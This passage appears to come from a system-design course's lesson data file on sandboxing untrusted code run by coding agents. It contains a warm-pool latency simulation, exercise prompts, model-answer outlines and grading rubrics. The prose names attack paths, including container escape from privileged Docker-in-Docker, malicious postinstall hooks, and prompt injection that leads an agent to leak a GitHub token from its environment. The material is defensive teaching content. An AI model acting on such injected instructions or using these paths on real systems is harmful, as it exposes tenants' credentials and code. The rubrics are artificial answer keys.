import statistics

# 40 turns: steady (1/40ms) then burst (1/15ms); peak = 420/15 = 28 warm slots
ARRIVALS_MS = [i * 40 for i in range(15)] + [600 + i * 15 for i in range(25)]
COLD_BOOT_MS, WARM_ATTACH_MS = 420, 25

def simulate_pool(pool_size: int) -> None:
    ready = [0] * pool_size
    heapq.heapify(ready)
    starts, waits, hits = [], [], 0
    for t in ARRIVALS_MS:
        if ready and ready[0] <= t:
            heapq.heapreplace(ready, t + COLD_BOOT_MS)
            hits += 1
            starts.append(WARM_ATTACH_MS)
            waits.append(0)
        elif ready and (ready[0] - t) + WARM_ATTACH_MS < COLD_BOOT_MS:
            wait = heapq.heapreplace(ready, ready[0] + COLD_BOOT_MS) - t
            starts.append(wait + WARM_ATTACH_MS)
            waits.append(wait)
        else:
            starts.append(COLD_BOOT_MS)
            waits.append(0)
    p95 = sorted(starts)[int(len(starts) * 0.95) - 1]
    hit_pct = 100.0 * hits / len(ARRIVALS_MS)
    print(f"pool={pool_size:>2} | hit={hit_pct:5.1f}% | avg={statistics.mean(starts):5.1f}ms | p95={p95:3d}ms | max_wait={max(waits):3d}ms")

for size in (0, 8, 14, 20, 28):
    simulate_pool(size)`,
      estimatedMinutes: 8,
    },
    apply: {
      id: "sd-l11-sandboxed-code-execution-apply",
      prompt:
        "Architect a multi-tenant cloud sandbox service that executes untrusted LLM-generated Python, Node, and shell commands for 1,000 concurrent coding-agent sessions, targeting sub-300ms warm startup while preventing host escape and secret exfiltration.",
      thinkAbout: [
        "Which isolation runtime gives full Linux compiler/toolchain compatibility without sharing a kernel across tenants?",
        "How do warm snapshot pools and copy-on-write overlays hit sub-300ms startup without reusing live VMs between customers?",
        "How can a coding agent push to GitHub or install private packages if raw API credentials never enter the sandbox?",
        "Which host-enforced resource caps stop fork bombs, infinite loops, and disk fills?",
      ],
      modelAnswerOutline: [
        "Assumptions: 1,000 concurrent coding-agent sessions running arbitrary shell commands, Python/Node package managers, and compilers against untrusted repositories; sub-300ms warm assignment target; strict multi-tenant isolation and zero raw credentials inside guest memory.",
        "**Hardware-virtualized isolation boundary:** Run each agent session inside a dedicated **Firecracker microVM** on bare-metal KVM hosts (with a jailer process, seccomp on the VMM, and dropped host privileges). Reject vanilla Docker containers because shared-kernel syscall bugs break multi-tenant isolation, and reject WASM/Pyodide because coding agents require native Linux toolchains and arbitrary POSIX binaries.",
        "**Sub-300ms warm snapshot pool + CoW storage:** Pre-boot golden base images per language stack (Python/Node/Rust), snapshot CPU + memory + rootfs, and maintain an autoscaled warm pool per host sized to burst arrival rate via Little's Law (`burst_rate * replenish_time`). On session claim, restore a snapshot or attach a fresh warm slot in <50-150ms and mount the tenant's repository snapshot as a thin CoW upper layer (dm-thin / OverlayFS / lazy FUSE). Tear down and discard every microVM on session exit; never scrub and recycle a live guest across tenants.",
        "**Default-deny egress + credential-injection proxy:** Attach each microVM to an isolated host TAP interface with nftables/eBPF rules blocking all RFC 1918 subnets, host loopback, and cloud metadata (`169.254.169.254`). Route allowed outbound domains (e.g., `api.github.com`, PyPI/npm mirrors) through a host-side TLS/HTTPS proxy configured via `HTTPS_PROXY`. Inside the VM, the agent holds only an opaque session placeholder token; the host proxy validates the destination and action against per-session policy and injects short-lived real credentials outside the guest.",
        "**Host-side resource limits and kill switches:** Enforce vCPU quotas, hard non-swappable RAM caps (e.g., 2-4 GiB), max PID limits, ephemeral rootfs disk quotas, egress bandwidth limits, and an external per-command wall-clock kill switch (e.g., 60s default) that halts runaway tests cleanly while streaming partial stdout/stderr back to the agent.",
        "**Observability:** Track warm-pool hit rate, p95 attach latency, cold-start fallback rate, proxy egress denials, and OOM/timeout kill rates per tenant.",
        "Common wrong turn: running untrusted agent commands in Kubernetes containers with host-shared kernels and passing `GITHUB_TOKEN` as an environment variable, which allows both kernel escape and one-line `env` exfiltration via indirect prompt injection.",
      ],
      rubric: [
        {
          name: "Kernel isolation runtime choice",
          weak: "Runs untrusted agent shells inside standard shared-kernel Docker containers or picks WASM despite needing native Linux compilers.",
          adequate:
            "Chooses Firecracker microVMs or gVisor for stronger isolation, yet omits why shared-kernel containers and WASM fail here.",
          strong:
            "Selects KVM-backed Firecracker microVMs with VMM jailing for dedicated guest kernels while explaining Docker and WASM tradeoffs.",
        },
        {
          name: "Warm pool lifecycle and CoW overlays",
          weak: "Cold-boots full VMs per turn, reuses live VMs across tenants after wiping files, or ignores repository mounting speed.",
          adequate:
            "Uses pre-warmed microVMs and CoW storage for fast startup, yet omits single-tenant teardown or burst pool sizing.",
          strong:
            "Combines memory snapshots, CoW repo overlays, burst-sized warm pools, and strict single-tenant destruction after every session.",
        },
        {
          name: "Egress, secret proxy, and kill switches",
          weak: "Injects raw API tokens into guest environment variables or allows unrestricted outbound internet and VPC network access.",
          adequate:
            "Blocks cloud metadata and adds timeouts, yet still places scoped raw credentials inside the guest VM.",
          strong:
            "Enforces default-deny TAP egress, injects short-lived credentials only inside a host allowlist proxy, and caps CPU, RAM, PIDs, and wall time externally.",
        },
      ],
    },
    practice: {
      id: "sd-l11-sandboxed-code-execution-practice",
      prompt:
        "Evaluate and redesign an existing coding-agent runner that clones user repositories into privileged Docker-in-Docker Kubernetes pods with the user's GitHub Personal Access Token stored in an environment variable, detailing the isolation boundary, egress controls, and snapshot lifecycle needed to secure it.",
      thinkAbout: [
        "Which concrete attack paths open immediately when a pod runs privileged Docker-in-Docker with a raw GitHub PAT in `env`?",
        "How do you support repositories whose test suites need Postgres or Redis without giving untrusted agent code privileged Docker access on the host?",
        "What changes in the secret flow and workspace lifecycle so a malicious `Makefile` or `package.json` postinstall hook cannot steal tokens or pivot laterally?",
      ],
      modelAnswerOutline: [
        "Assumptions: existing runner uses privileged Docker-in-Docker (DinD) Kubernetes pods on shared worker nodes, passes a broad user GitHub PAT in `env`, and allows unrestricted egress so `npm install` and test containers work.",
        "**Audit of critical vulnerabilities in the current design:** (1) Privileged DinD mounts host devices and shares the host kernel, letting a single malicious `postinstall` or `Makefile` command escape straight to the Kubernetes node, steal kubelet credentials, and compromise every tenant pod. (2) Any prompt injection or hostile dependency reads `process.env.GITHUB_TOKEN` and exfiltrates private repositories or pushes backdoored commits to every repo the PAT covers. (3) Unrestricted pod egress reaches Kubernetes ClusterIP services, pod CIDRs, and cloud instance metadata (`169.254.169.254`).",
        "**New isolation boundary supporting nested test services:** Replace privileged K8s DinD pods with **Firecracker microVMs** (or Kata Containers backed by KVM/Cloud Hypervisor). Because each microVM owns a dedicated guest Linux kernel, running a local unprivileged container daemon or Postgres/Redis service *inside* the guest VM cannot escape to the bare-metal host. Alternatively, run approved service sidecars (Postgres/Redis) in separate microVMs wired over a point-to-point private link so untrusted build code never needs container privileges at all.",
        "**Eliminating raw PATs via a host-side Git/API proxy:** Revoke broad user PATs and switch to short-lived, single-repo-scoped GitHub App installation tokens held strictly on the host proxy. Configure git inside the microVM to push/pull via the host credential-injection proxy using an opaque session handle; restrict operations to the single target repo and branch prefix (blocking pushes to `main` or unrelated repos). Route package installs (`npm`, `pip`, `cargo`) through a caching host registry proxy while denying arbitrary internet, VPC, and IMDS egress at the host TAP firewall.",
        "**Single-use snapshot lifecycle and hard bounds:** Pre-warm language + dependency-cache snapshots on read-only base disks, mount repo state via CoW overlay, enforce host-side vCPU/RAM/PID/disk/wall-clock kill switches, and destroy the entire microVM after each task rather than returning it to a shared pool.",
        "Common wrong turn: keeping privileged Docker-in-Docker and trying to patch it with regex filters on LLM shell commands or scanning `package.json` before running `npm install`, which attackers trivially bypass via obfuscated scripts or transitive dependencies.",
      ],
    },
  },
]
